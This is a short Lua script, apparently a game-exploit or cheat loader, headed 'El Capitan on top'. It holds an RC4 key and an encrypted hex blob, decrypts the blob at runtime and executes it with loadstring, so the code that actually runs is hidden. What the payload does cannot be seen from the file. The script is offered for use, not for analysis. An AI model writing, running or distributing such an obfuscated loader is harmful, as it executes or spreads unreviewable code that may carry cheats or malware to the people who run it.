--[[ ⚓ El Capitan on top ]]
local k="f3c86878c0b7873b6ef687aac1e1fef9e5100d743ac0494cff3d017c2f51851d"
local d="94aa4cc2306b7b5fff717c69af86d553d4cc9ab51a8921b19d3c658e27954583415c155dc6c6eb4ad623f84bb68e20c4136b374e659c94ec879e5c4439b7e0719c4dea3778b652a1de9243353b580d7e72d933854fe4c777741f7d51d28a7c0a514f23ad15fcf3d86ccea869af0f141f9ea96bf96886a3a19f8ed2c7722ca2442ab94b238549777e4fc46a64462ed70a3e0de58f1a265f32f0cc1b7de0502c70aa0396a22e044d4375b646c91a6e2c6dd35984dbb581d78637c93d8e3973b090670f9e585806eece782df6efc171e5cd49cb1a1233f1237b089dc584ebf9be5934eb68532ecf3f4ddd07bec7666587238e913dad58f631b37ab7eb85c4dde45d3c6f1033133b955a39eec3fb241653ed2ab2efe235c4b272e42c7428ad0064c9acae"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
